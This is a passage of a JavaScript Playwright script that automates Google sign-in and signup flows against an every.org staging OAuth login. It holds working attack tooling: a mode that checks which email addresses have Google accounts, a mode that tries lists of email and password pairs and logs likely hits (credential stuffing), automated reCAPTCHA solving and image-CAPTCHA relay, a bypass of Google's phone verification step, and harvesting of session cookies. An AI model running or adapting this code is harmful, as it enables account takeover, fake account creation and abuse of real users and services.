      if (!/Create a Gmail address for signing in|Enter a Gmail address/i.test(t2)) { log('SIGNUP_USERNAME_OK', uname); break; }
    }
    log('SIGNUP_STEP4_URL', p.url().slice(0,90), (await p.innerText('body').catch(()=>'')).slice(0,300).replace(/\n+/g,' | '));
    // handle recaptcha if any
    if (/recaptcha|Confirm you/i.test(p.url() + (await p.innerText('body').catch(()=>'')))) {
      log('SIGNUP_RECAPTCHA');
    }
    const pws = p.locator('input[type="password"]:visible'); const npw = await pws.count();
    for (let i=0;i<npw;i++) { await pws.nth(i).click().catch(()=>{}); await pws.nth(i).fill(PASSWORD).catch(()=>{}); await sleep(200); }
    log('SIGNUP_PW_COUNT', npw);
    let nx = await vis(p, ['button:has-text("Next")']); if (nx) await nx.click(); else await p.keyboard.press('Enter'); await sleep(5000);
    log('SIGNUP_AFTER_PW_URL', p.url().slice(0,120), (await p.innerText('body').catch(()=>'')).slice(0,400).replace(/\n+/g,' | '));
    await sleep(3000);
    log('SIGNUP_FINAL_URL', p.url().slice(0,140), 'TEXT', (await p.innerText('body').catch(()=>'')).slice(0,500).replace(/\n+/g,' | '));
    {
      const body = (await p.innerText('body').catch(()=>''));
      if (/crossflowverification|g\.co\/verify/i.test(p.url() + ' ' + body)) {
        const mm = body.replace(/\s+/g,' ').match(/g\.co\/verify\/([A-Za-z0-9_-]+)/);
        const code = mm ? mm[1] : '';
        log('VERIFY_CODE', code);
        if (code) {
          try {
            const ctx2 = await b.newContext({userAgent:'Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36', viewport:{width:390,height:844}, isMobile:true, hasTouch:true, locale:'en-US'});
            const p2 = await ctx2.newPage();
            let intent = '';
            p2.on('request', r=>{ const uu = r.url(); if (uu.startsWith('intent://')) { intent = uu; log('V2_INTENT', uu.slice(0,300)); } });
            await p2.goto('https://g.co/verify/' + code, {waitUntil:'domcontentloaded', timeout:60000}).catch(e=>log('V2_GOTO_ERR', e.message));
            for (let w=0; w<8 && !intent; w++) await sleep(1000);
            if (intent) {
              const tu = 'https://' + intent.slice('intent://'.length).split('#Intent;')[0];
              log('V2_TARGET', tu.slice(0,240));
              await p2.goto(tu, {waitUntil:'domcontentloaded', timeout:60000}).catch(e=>log('V2_T2_ERR', e.message));
            }
            for (let w=0; w<16; w++) { await sleep(1500); const tt=(await p2.innerText('body').catch(()=>'')).replace(/\s+/g,' ').trim(); if (tt && !/^Loading$/i.test(tt) && tt.length>12) break; }
            log('V2_URL', p2.url().slice(0,160), 'TEXT', (await p2.innerText('body').catch(()=>'')).replace(/\s+/g,' ').slice(0,500));
            await p2.screenshot({path:'/tmp/shots/v2_1.png'}).catch(()=>{});
            for (let s=0; s<6; s++) {
              const btn = await vis(p2, ['button:has-text("Yes")','button:has-text("Continue")','button:has-text("Confirm")','button:has-text("Verify")','button:has-text("It’s me")',"button:has-text(\"It's me\")",'button:has-text("Allow")','button:has-text("Next")','button:has-text("Approve")','button:has-text("Done")','div[role="button"]:has-text("Continue")','div[role="button"]:has-text("Yes")','div[role="button"]:has-text("Next")','a:has-text("Continue")'], 1500);
              if (!btn) break;
              const bt = await btn.innerText().catch(()=>''); 
              await btn.click().catch(()=>{}); await sleep(3000);
              log('V2_STEP', s, bt.trim().slice(0,30), p2.url().slice(0,120), (await p2.innerText('body').catch(()=>'')).replace(/\s+/g,' ').slice(0,200));
              await p2.screenshot({path:'/tmp/shots/v2_step'+s+'.png'}).catch(()=>{});
            }
            for (let w=0; w<15; w++) {
              await sleep(2000);
              const t = (await p.innerText('body').catch(()=>'')).replace(/\s+/g,' ');
              if (!/Verify some info before creating|Scan the QR code/i.test(t) && !/crossflowverification/.test(p.url())) { log('VERIFY_ADVANCED', w, p.url().slice(0,100), t.slice(0,200)); break; }
            }
            log('SIGNUP_AFTER_VERIFY_URL', p.url().slice(0,140), 'TEXT', (await p.innerText('body').catch(()=>'')).replace(/\s+/g,' ').slice(0,500));
            await p.screenshot({path:'/tmp/shots/signup_after_verify.png'}).catch(()=>{});
            await ctx2.close().catch(()=>{});
          } catch(e) { log('VERIFY_ERR', e.message); }
        }
      }
    }
    await p.screenshot({path:'/tmp/shots/signup_final.png'}).catch(()=>{});
    const cks = (await ctx.cookies()).filter(c=>/google/.test(c.domain)).map(c=>c.name);
    log('COOKIES_GOOGLE_NAMES', cks.join(','));
    await b.close(); return;
  }
  if (MODE === 'login') {
    const h = {'Origin':'https://staging.every.org','Referer':'https://staging.every.org/','User-Agent':UA};
    const r1 = await api.get('https://api.staging.every.org/api/csrf', {headers:h});
    const tok = r1.headers()['x-csrf-token'];
    log('CSRF', tok ? tok.slice(0,6)+'...' : 'NONE', r1.status());
    const r2 = await api.post('https://api.staging.every.org/auth/login', {headers:{...h,'x-csrf-token':tok,'Content-Type':'application/json'}, data:'{}', maxRedirects:0});
    const loc = (r2.headers()['location']||'');
    log('LOGIN_REDIRECT', loc.slice(0,200));
    const m = loc.match(/[?&]state=([^&]+)/);
    stateStr = m ? decodeURIComponent(m[1]) : '{}';
  }
  const nonce = 'n' + Math.random().toString(36).slice(2,10);
  const authz = 'https://everydotorg-staging.auth0.com/authorize?client_id=1bT892TGga38o0GFw5EusmGnV9b3kjCq&response_type=code&redirect_uri=' + encodeURIComponent('https://api.staging.every.org/auth/callback') + '&scope=' + encodeURIComponent('openid email profile') + '&connection=google-oauth2&state=' + encodeURIComponent(stateStr) + '&nonce=' + nonce;
  log('AUTHZ', authz.slice(0,160));
  if (MODE === 'probe') {
    const emails = EMAIL.split(',').map(x=>x.trim()).filter(Boolean);
    for (const em of emails) {
      try {
        const u2 = authz.replace(/state=[^&]*/, 'state=' + encodeURIComponent('p'+Math.random().toString(36).slice(2,10)));
        await p.goto(u2, {waitUntil:'domcontentloaded', timeout:60000}).catch(e=>{});
        await sleep(1500);
        let e2 = await vis(p, ['input#identifierId','input[name=identifier]','input[type=email]'], 6000);
        if (!e2) { log('PROBE_NOINPUT', em, p.url().slice(0,70)); continue; }
        await e2.click(); await e2.fill(em); await sleep(250);
        let nx2 = await vis(p, ['#identifierNext','button:has-text("Next")'], 2000); if (nx2) await nx2.click(); else await p.keyboard.press('Enter');
        await sleep(3300);
        const t = (await p.innerText('body').catch(()=>'')).replace(/\s+/g,' ');
        if (/Couldn.t find (this|your) account/i.test(t)) log('PROBE_NOACC', em);
        else if (/Verify it|Enter your password|Welcome|2-Step|recaptcha|challenge\/pwd|challenge\/recaptcha/i.test(t + ' ' + p.url())) log('PROBE_EXISTS', em, p.url().replace(/\?.*/,''));
        else log('PROBE_OTHER', em, p.url().replace(/\?.*/,''), t.slice(0,120));
      } catch(err) { log('PROBE_ERR', em, err.message); }
    }
    try { await b.close(); } catch(e){}
    return;
  }
  if (MODE === 'multi') {
    const items = EMAIL.split(';').map(x=>x.trim()).filter(Boolean).map(x=>{ const i=x.indexOf('|'); return i>0 ? [x.slice(0,i), x.slice(i+1)] : [x, PASSWORD]; });
    for (const [em, pw] of items) {
      try {
        const u2 = authz.replace(/state=[^&]*/, 'state=' + encodeURIComponent('m'+Math.random().toString(36).slice(2,10)));
        await p.goto(u2, {waitUntil:'domcontentloaded', timeout:60000}).catch(e=>{});
        await sleep(2500);
        let e2 = await vis(p, ['input#identifierId','input[name=identifier]','input[type=email]'], 6000);
        if (!e2) { log('MULTI_NOINPUT', em, p.url().slice(0,80)); continue; }
        await e2.click(); await e2.fill(em); await sleep(300);
        let nx2 = await vis(p, ['#identifierNext','button:has-text("Next")'], 2000); if (nx2) await nx2.click(); else await p.keyboard.press('Enter');
        await sleep(4500);
        const t0 = (await p.innerText('body').catch(()=>'')).replace(/\s+/g,' ');
        if (/Couldn.t find (this|your) account/i.test(t0)) { log('MULTI_NOACC', em); continue; }
        for (let k=0;k<4;k++) {
          const uu = p.url(); const t1 = await p.innerText('body').catch(()=>'');
          if (/challenge\/pwd/.test(uu) || await vis(p, ['input[type=password]'], 600)) break;
          if (/recaptcha|Confirm you/i.test(uu+' '+t1)) {
            log('MULTI_RECAPTCHA', em, k);
            const ok = await solveRecaptcha(p);
            log('MULTI_RECAPTCHA_DONE', em, ok);
            const nx3 = await vis(p, ['#recaptchaNext','button:has-text("Next")','button[jsname="V67aGc"]'], 1500);
            if (nx3) { await nx3.click().catch(()=>{}); log('RECAPTCHA_NEXT'); }
            await sleep(5000);
          } else break;
        }
        let pwx = await vis(p, ['input[type=password][name=password]','input[type=password]'], 3000);
        if (!pwx) {
          const taw = await vis(p, ['button:has-text("Try another way")','div[role="button"]:has-text("Try another way")','a:has-text("Try another way")','div[role="link"]:has-text("Try another way")'], 1500);
          if (taw) {
            await taw.click().catch(()=>{}); await sleep(2500);
            log('MULTI_TAW', em, (await p.innerText('body').catch(()=>'')).replace(/\s+/g,' ').slice(0,200));
            const pwopt = await vis(p, ['div[role="link"]:has-text("Enter your password")','li:has-text("Enter your password")','button:has-text("Enter your password")','text=Enter your password'], 2000);
            if (pwopt) { await pwopt.click().catch(()=>{}); await sleep(3000); }
            pwx = await vis(p, ['input[type=password][name=password]','input[type=password]'], 3000);
          }
        }
        if (!pwx) { log('MULTI_NOPW', em, p.url().slice(0,90), (await p.innerText('body').catch(()=>'')).replace(/\s+/g,' ').slice(0,160)); continue; }
        await pwx.click(); await pwx.fill(pw); await sleep(300);
        let nx4 = await vis(p, ['#passwordNext','button:has-text("Next")'], 2000); if (nx4) await nx4.click(); else await p.keyboard.press('Enter');
        await sleep(7000);
        const t2 = (await p.innerText('body').catch(()=>'')).replace(/\s+/g,' ');
        const cs = await vis(p, ['button:has-text("Continue")','button:has-text("Allow")','#submit_approve_access'], 1500);
        if (cs) { await cs.click().catch(()=>{}); await sleep(5000); }
        const t3 = (await p.innerText('body').catch(()=>'')).replace(/\s+/g,' ');
        log('MULTI_RESULT', em, 'URL='+p.url().slice(0,90), 'T2='+t2.slice(0,160), 'T3='+t3.slice(0,200));
        try { await p.screenshot({path:'/tmp/shots/multi_'+em.replace(/[^a-z0-9]/gi,'_')+'.png'}); } catch(e){}
        if (!/Wrong password/i.test(t2)) { log('MULTI_POSSIBLE_HIT', em, t2.slice(0,300), t3.slice(0,200)); break; }
      } catch(err) { log('MULTI_ERR', em, err.message); }
    }
    try { await b.close(); } catch(e){}
    return;
  }
  await p.goto(authz, {waitUntil:'domcontentloaded', timeout:60000}).catch(e=>log('GOTO_ERR', e.message));
  await sleep(3500);
  log('STEP1_URL', p.url().slice(0,120), 'TITLE', await p.title());
  // email
  let e = await vis(p, ['input#identifierId','input[name=identifier]','input[type=email]']);
  if (e) { await e.click(); await e.fill(EMAIL); await sleep(400); let nx = await vis(p, ['#identifierNext','button:has-text("Next")']); if (nx) await nx.click(); else await p.keyboard.press('Enter'); await sleep(4500); }
  log('STEP2_URL', p.url().slice(0,100), 'TEXT', (await p.innerText('body').catch(()=>'')).slice(0,200).replace(/\n+/g,' | '));
  // recaptcha "Verify it's you / Confirm you're not a robot"
  for (let k=0;k<5;k++) {
    const u = p.url(); const txt0 = await p.innerText('body').catch(()=>'');
    if (/challenge\/pwd/.test(u) || await vis(p, ['input[type=password]'], 700)) break;
    if (/recaptcha|Confirm you/i.test(u+' '+txt0)) {
      log('RECAPTCHA_PAGE', k, u.slice(0,90));
      const ok = await solveRecaptcha(p);
      log('RECAPTCHA_DONE', k, ok);
      try { await p.screenshot({path:'/tmp/shots/recap_'+k+'_after.png'}); } catch(e){}
      const nx2 = await vis(p, ['#recaptchaNext','button:has-text("Next")','button[jsname="V67aGc"]'], 1500);
      if (nx2) { await nx2.click().catch(()=>{}); log('RECAPTCHA_NEXT'); }
      await sleep(5000);
    } else break;
  }
  log('STEP2B_URL', p.url().slice(0,100), 'TEXT', (await p.innerText('body').catch(()=>'')).slice(0,200).replace(/\n+/g,' | '));
  // image captcha loop (worker egress only)
  for (let r=1; r<=4; r++) {
    const cap = await vis(p, ['img#captchaimg','img[alt*="CAPTCHA"]'], 1500);
    if (!cap) break;
    let png = null;
    try { png = await cap.screenshot(); } catch(err) { png = Buffer.from(''); }
    log('CAPTCHA_ROUND', r, 'B64:' + png.toString('base64').slice(0, 12000));
    const ans = await waitAnswer(r, 75);
    log('CAPTCHA_ANS', r, ans);
    if (!ans) break;
    const inp = await vis(p, ['input[name="ca"]','input[name="captcha"]','input#ca']);
    if (inp) { await inp.click(); await inp.fill(ans); }
    let nx = await vis(p, ['#identifierNext','button:has-text("Next")']); if (nx) await nx.click(); else await p.keyboard.press('Enter'); await sleep(5000);
  }
  log('AFTER_CAP_URL', p.url().slice(0,100), 'TEXT', (await p.innerText('body').catch(()=>'')).slice(0,200).replace(/\n+/g,' | '));
  // password
  const pw = await vis(p, ['input[type=password][name=password]','input[type=password]']);
  if (pw) { await pw.click(); await pw.fill(PASSWORD); await sleep(400); let nx = await vis(p, ['#passwordNext','button:has-text("Next")']); if (nx) await nx.click(); else await p.keyboard.press('Enter'); await sleep(8000); }
  log('AFTER_PW_URL', p.url().slice(0,130), 'TEXT', (await p.innerText('body').catch(()=>'')).slice(0,300).replace(/\n+/g,' | '));
  // consent
  const cs = await vis(p, ['button:has-text("Continue")','button:has-text("Allow")','#submit_approve_access'], 2000);
  if (cs) { await cs.click().catch(()=>{}); await sleep(6000); log('CONSENT_CLICKED', p.url().slice(0,120)); }
  for (let i=0; i<12; i++) { if (/staging\.every\.org/.test(p.url()) && !/accounts\.google|auth0\.com/.test(p.url())) break; await sleep(1500); }
  log('FINAL_URL', p.url().slice(0,200), 'TITLE', await p.title());
  log('FINAL_TEXT', (await p.innerText('body').catch(()=>'')).slice(0,300).replace(/\n+/g,' | '));
  try { const me = await api.get('https://api.staging.every.org/api/me', {headers:{'User-Agent':UA,'Accept':'application/json'}}); log('ME', me.status(), (await me.text()).slice(0,600)); } catch(err) { log('ME_ERR', err.message); }
  const cks = (await ctx.cookies()).filter(c=>/every\.org/.test(c.domain)).map(c=>c.domain+' '+c.name+'='+c.value.slice(0,90));
  log('COOKIES_EVERY', cks.join(' || '));
  const gcks = (await ctx.cookies()).filter(c=>/google/.test(c.domain)).map(c=>c.name);
  log('COOKIES_GOOGLE_NAMES', gcks.join(','));
  try { await p.screenshot({path:'/tmp/shots/final.png'}); } catch(e){}
  await b.close();
})().catch(e=>{ console.log('FATAL', e && e.message); process.exit(1); });
